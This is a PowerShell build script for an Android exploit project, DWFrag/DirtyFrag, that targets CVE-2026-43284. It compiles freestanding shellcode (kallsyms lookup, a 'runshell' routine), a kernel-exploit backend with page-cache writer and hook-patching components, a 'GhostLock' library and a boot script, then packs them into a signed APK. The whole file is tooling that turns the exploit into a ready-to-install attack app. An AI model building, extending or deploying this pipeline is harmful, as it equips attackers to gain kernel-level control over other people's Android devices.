# SPDX-License-Identifier: GPL-3.0-or-later
# DWFrag / DirtyFrag one-shot build script.
# Toolchain paths and signing credentials come from environment variables or
# the gitignored build.local.ps1 next to this script. See README.md.
param(
  [switch]$Clean
)

$ErrorActionPreference = "Continue"

# ---- Local configuration (overridden by build.local.ps1 when present) ----
$NDK = $env:ANDROID_NDK
if (-not $NDK) { $NDK = $env:ANDROID_NDK_HOME }
$BT = $env:ANDROID_BUILD_TOOLS
$AJ = $env:ANDROID_JAR
$JDK = $env:DW_JDK_BIN
if (-not $JDK -and $env:JAVA_HOME) { $JDK = Join-Path $env:JAVA_HOME "bin" }
$WSL_NDK = $env:GHOSTLOCK_NDK
$KS_PASS = $env:DW_KEYSTORE_PASS
$KS_ALIAS = $env:DW_KEY_ALIAS
if (-not $KS_ALIAS) { $KS_ALIAS = "dw" }

$LOCAL_CONFIG = Join-Path $PSScriptRoot "build.local.ps1"
if (Test-Path -LiteralPath $LOCAL_CONFIG) {
  . $LOCAL_CONFIG
}

function Require-Dir {
  param([string]$Name, [string]$Path, [string]$Hint)
  if ([string]::IsNullOrWhiteSpace($Path) -or -not (Test-Path -LiteralPath $Path -PathType Container)) {
    throw "$Name is not configured or missing: '$Path'. $Hint"
  }
}

function Require-File {
  param([string]$Name, [string]$Path, [string]$Hint)
  if ([string]::IsNullOrWhiteSpace($Path) -or -not (Test-Path -LiteralPath $Path -PathType Leaf)) {
    throw "$Name is not configured or missing: '$Path'. $Hint"
  }
}

$CONFIG_HINT = "Create build.local.ps1 (gitignored) or set the matching environment variable; see README.md."
Require-Dir  "ANDROID_NDK"         $NDK $CONFIG_HINT
Require-File "ANDROID_JAR"         $AJ  $CONFIG_HINT
Require-Dir  "ANDROID_BUILD_TOOLS" $BT  $CONFIG_HINT
Require-Dir  "JDK bin directory"   $JDK $CONFIG_HINT
if ([string]::IsNullOrEmpty($KS_PASS)) {
  throw "Keystore password is not configured. Set DW_KEYSTORE_PASS or `$KS_PASS in build.local.ps1."
}
if (-not (Get-Command node -ErrorAction SilentlyContinue)) {
  throw "node was not found in PATH."
}

# ---- Toolchain ----
$TOOLCHAIN = Join-Path $NDK "toolchains\llvm\prebuilt\windows-x86_64"
$LLVM_BIN = Join-Path $TOOLCHAIN "bin"
$CC = Join-Path $LLVM_BIN "aarch64-linux-android29-clang.cmd"
Require-File "NDK clang"     $CC $CONFIG_HINT
Require-File "ld.lld"        (Join-Path $LLVM_BIN "ld.lld.exe") $CONFIG_HINT
Require-File "llvm-objcopy"  (Join-Path $LLVM_BIN "llvm-objcopy.exe") $CONFIG_HINT
Require-File "javac"         (Join-Path $JDK "javac.exe") $CONFIG_HINT
Require-File "java"          (Join-Path $JDK "java.exe") $CONFIG_HINT
Require-File "keytool"       (Join-Path $JDK "keytool.exe") $CONFIG_HINT
Require-File "aapt2"         (Join-Path $BT "aapt2.exe") $CONFIG_HINT
Require-File "zipalign"      (Join-Path $BT "zipalign.exe") $CONFIG_HINT
Require-File "d8.jar"        (Join-Path $BT "lib\d8.jar") $CONFIG_HINT
Require-File "apksigner.jar" (Join-Path $BT "lib\apksigner.jar") $CONFIG_HINT

# ---- Project paths ----
$PROJECT   = $PSScriptRoot
$SRC_A     = Join-Path $PROJECT "src\android"
$SRC_BACKEND = Join-Path $PROJECT "src\core\session\backend"
$SRC_DF      = Join-Path $SRC_BACKEND "cve_2026_43284"
$SRC_S       = Join-Path $SRC_DF "payloads"
$SRC_O       = Join-Path $PROJECT "src\ondevice"
$SRC_G     = Join-Path $PROJECT "src\core"
$BUILD     = Join-Path $PROJECT "build"
$DIST      = Join-Path $PROJECT "dist\apk"
$DIST_SC   = Join-Path $PROJECT "dist\shellcode"
$DIST_OD   = Join-Path $PROJECT "dist\ondevice"
$DIST_PR   = Join-Path $PROJECT "dist\profiles"
$KEYS      = Join-Path $PROJECT "keys"

if ($Clean) {
  Remove-Item -Recurse -Force $BUILD, $DIST, $DIST_SC, $DIST_OD, $DIST_PR -ErrorAction SilentlyContinue
}
New-Item -ItemType Directory -Force -Path $BUILD, "$BUILD\lib\arm64-v8a", "$BUILD\apk", $DIST, $DIST_SC, $DIST_OD, $DIST_PR, $KEYS | Out-Null
Remove-Item -Recurse -Force "$BUILD\classes", "$BUILD\dex" -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force -Path "$BUILD\classes", "$BUILD\dex" | Out-Null

Write-Output "== [1/9] shellcode"
& $CC -Oz -ffreestanding -fno-stack-protector -fno-builtin -fno-asynchronous-unwind-tables -fno-unwind-tables -nostdlib -c "$SRC_S\kallsyms.c" -o "$BUILD\kallsyms.o"
if ($LASTEXITCODE -ne 0) { throw "shellcode kallsyms compile failed" }
& $CC -Oz -ffreestanding -fno-stack-protector -fno-builtin -fno-asynchronous-unwind-tables -fno-unwind-tables -nostdlib -c "$SRC_S\main.c" -o "$BUILD\main.o"
if ($LASTEXITCODE -ne 0) { throw "shellcode main compile failed" }
& $CC -Oz -ffreestanding -fno-stack-protector -fno-builtin -fno-asynchronous-unwind-tables -fno-unwind-tables -nostdlib -c "$SRC_S\runshell.c" -o "$BUILD\runshell.o"
if ($LASTEXITCODE -ne 0) { throw "shellcode runshell compile failed" }
& $CC -c "$SRC_S\entry.S" -o "$BUILD\entry.o"
if ($LASTEXITCODE -ne 0) { throw "shellcode entry compile failed" }
& $CC -c "$SRC_S\syscall.S" -o "$BUILD\syscall.o"
if ($LASTEXITCODE -ne 0) { throw "shellcode syscall compile failed" }
& "$LLVM_BIN\ld.lld.exe" -T "$SRC_S\link.ld" -e entry -o "$BUILD\shell.elf" "$BUILD\entry.o" "$BUILD\main.o" "$BUILD\runshell.o" "$BUILD\kallsyms.o" "$BUILD\syscall.o"
if ($LASTEXITCODE -ne 0) { throw "shellcode link failed" }
& "$LLVM_BIN\llvm-objcopy.exe" -O binary "$BUILD\shell.elf" "$BUILD\shell.bin"
if ($LASTEXITCODE -ne 0) { throw "shellcode objcopy failed" }
Copy-Item "$BUILD\shell.bin" "$DIST_SC\shell.bin" -Force
Copy-Item "$BUILD\shell.bin" "$DIST_SC\sc_blob.bin" -Force
Copy-Item "$BUILD\shell.bin" "$BUILD\sc_blob.bin" -Force
Get-Item "$DIST_SC\shell.bin" | Select-Object Name, Length

Write-Output "== [2/9] profile_template"
& node "$PROJECT\scripts\gen_profile_v2.js" "$PROJECT\config\cfg_imgalias.json" "$DIST_PR\profile_template.bin"
if ($LASTEXITCODE -ne 0) { throw "profile template generate failed" }

Write-Output "== [3/9] on-device helper + boot script"
& $CC -Oz -ffreestanding -fno-builtin -fno-stack-protector -fno-asynchronous-unwind-tables -fno-unwind-tables -nostdlib -c "$SRC_O\mkprofile.c" -o "$BUILD\mkprofile.o"
if ($LASTEXITCODE -ne 0) { throw "mkprofile compile failed" }
& $CC -c "$SRC_O\mkprofile_entry.S" -o "$BUILD\mkprofile_entry.o"
if ($LASTEXITCODE -ne 0) { throw "mkprofile entry compile failed" }
& "$LLVM_BIN\ld.lld.exe" -static -e _start -o "$DIST_OD\libmkprofile.so" "$BUILD\mkprofile_entry.o" "$BUILD\mkprofile.o"
if ($LASTEXITCODE -ne 0) { throw "libmkprofile.so link failed" }
Copy-Item "$DIST_OD\libmkprofile.so" "$BUILD\lib\arm64-v8a\libmkprofile.so" -Force
Get-Item "$DIST_OD\libmkprofile.so" | Select-Object Name, Length
Copy-Item "$SRC_O\boot_w1.sh" "$DIST_OD\boot_w1.sh" -Force
Copy-Item "$DIST_PR\profile_template.bin" "$DIST_OD\profile_template.bin" -Force

Write-Output "== [4/9] GhostLock (libghostlock.so, WSL)"
if (-not (Test-Path -LiteralPath "$SRC_G\main.cpp")) {
  throw "GhostLock source missing: $SRC_G\main.cpp"
}
$ghostlockScript = Join-Path $PROJECT "scripts\build-ghostlock-wsl.sh"
$wslScript = (@(& wsl.exe -e wslpath -a "$ghostlockScript" 2>$null) | Select-Object -First 1)
if (-not $wslScript) { throw "wslpath failed for $ghostlockScript" }
if ($WSL_NDK) {
  & wsl.exe -e env "GHOSTLOCK_NDK=$WSL_NDK" bash $wslScript.Trim()
} else {
  & wsl.exe -e bash $wslScript.Trim()
}
if ($LASTEXITCODE -ne 0) { throw "GhostLock build failed" }
Copy-Item "$DIST_OD\libghostlock.so" "$BUILD\lib\arm64-v8a\libghostlock.so" -Force
Get-Item "$DIST_OD\libghostlock.so" | Select-Object Name, Length

Write-Output "== [5/9] DirtyFrag backend (libdirtyfrag.so)"
$dirtyFragSources = @(
  "$SRC_BACKEND\cve_2026_43284_backend.c",
  "$SRC_DF\dirtyfrag_procedure.c",
  "$SRC_DF\dirtyfrag_runtime.c",
  "$SRC_DF\xfrm_page_cache_writer.c",
  "$SRC_DF\elf64_aarch64.c",
  "$SRC_DF\hook_planner.c",
  "$SRC_DF\init_payload_builder.c",
  "$SRC_DF\patch_transaction.c"
)
Push-Location $BUILD
try {
  & $CC -O2 -static -fno-stack-protector -fomit-frame-pointer -I "$SRC_BACKEND" -I "$SRC_DF" -I "$BUILD" `
    -o "$BUILD\libdirtyfrag.so" @dirtyFragSources "-Wl,-z,max-page-size=16384"
  if ($LASTEXITCODE -ne 0) { throw "DirtyFrag build failed" }
} finally {
  Pop-Location
}
Copy-Item "$BUILD\libdirtyfrag.so" "$DIST_OD\libdirtyfrag.so" -Force
Copy-Item "$BUILD\libdirtyfrag.so" "$BUILD\lib\arm64-v8a\libdirtyfrag.so" -Force
Get-Item "$DIST_OD\libdirtyfrag.so" | Select-Object Name, Length

Write-Output "== [6/9] javac"
$javaFiles = Get-ChildItem "$SRC_A" -Filter "*.java" | ForEach-Object { $_.FullName }
& "$JDK\javac.exe" --release 11 -encoding UTF-8 -classpath $AJ -d "$BUILD\classes" $javaFiles
if ($LASTEXITCODE -ne 0) { throw "javac failed" }

Write-Output "== [7/9] d8"
$classes = Get-ChildItem "$BUILD\classes" -Recurse -Filter "*.class" | ForEach-Object { $_.FullName }
& "$JDK\java.exe" -cp "$BT\lib\d8.jar" com.android.tools.r8.D8 --release --min-api 29 --lib $AJ --output "$BUILD\dex" $classes
if ($LASTEXITCODE -ne 0) { throw "d8 failed" }
Get-ChildItem "$BUILD\dex" | Select-Object Name, Length

Write-Output "== [8/9] package APK"
& "$BT\aapt2.exe" link -o "$BUILD\apk\base.apk" -I $AJ --manifest "$SRC_A\AndroidManifest.xml"
if ($LASTEXITCODE -ne 0) { throw "aapt2 link failed" }
Add-Type -AssemblyName System.IO.Compression.FileSystem
$zip = [IO.Compression.ZipFile]::Open("$BUILD\apk\base.apk", 'Update')
try {
  [void][IO.Compression.ZipFileExtensions]::CreateEntryFromFile($zip, "$BUILD\dex\classes.dex", "classes.dex", [IO.Compression.CompressionLevel]::Optimal)
  [void][IO.Compression.ZipFileExtensions]::CreateEntryFromFile($zip, "$BUILD\lib\arm64-v8a\libdirtyfrag.so", "lib/arm64-v8a/libdirtyfrag.so", [IO.Compression.CompressionLevel]::Optimal)
  [void][IO.Compression.ZipFileExtensions]::CreateEntryFromFile($zip, "$BUILD\lib\arm64-v8a\libghostlock.so", "lib/arm64-v8a/libghostlock.so", [IO.Compression.CompressionLevel]::Optimal)
  [void][IO.Compression.ZipFileExtensions]::CreateEntryFromFile($zip, "$BUILD\lib\arm64-v8a\libmkprofile.so", "lib/arm64-v8a/libmkprofile.so", [IO.Compression.CompressionLevel]::Optimal)
} finally {
  $zip.Dispose()
}
& "$BT\zipalign.exe" -p -f 4 "$BUILD\apk\base.apk" "$BUILD\apk\aligned.apk"
if ($LASTEXITCODE -ne 0) { throw "zipalign failed" }

Write-Output "== [9/9] sign APK"
$ks = Join-Path $KEYS "dw.jks"
if (-not (Test-Path -LiteralPath $ks)) {
  & "$JDK\keytool.exe" -genkeypair -keystore $ks -storepass $KS_PASS -keypass $KS_PASS -alias $KS_ALIAS -keyalg RSA -keysize 2048 -validity 3650 -dname "CN=dw"
  if ($LASTEXITCODE -ne 0) { throw "keytool failed" }
}
& "$JDK\java.exe" -jar "$BT\lib\apksigner.jar" sign --ks $ks --ks-pass "pass:$KS_PASS" --key-pass "pass:$KS_PASS" --ks-key-alias $KS_ALIAS --out "$DIST\dwfrag.apk" "$BUILD\apk\aligned.apk"
if ($LASTEXITCODE -ne 0) { throw "apksigner failed" }
& "$JDK\java.exe" -jar "$BT\lib\apksigner.jar" verify --verbose "$DIST\dwfrag.apk" | Select-Object -First 8
Get-Item "$DIST\dwfrag.apk" | Select-Object FullName, Length
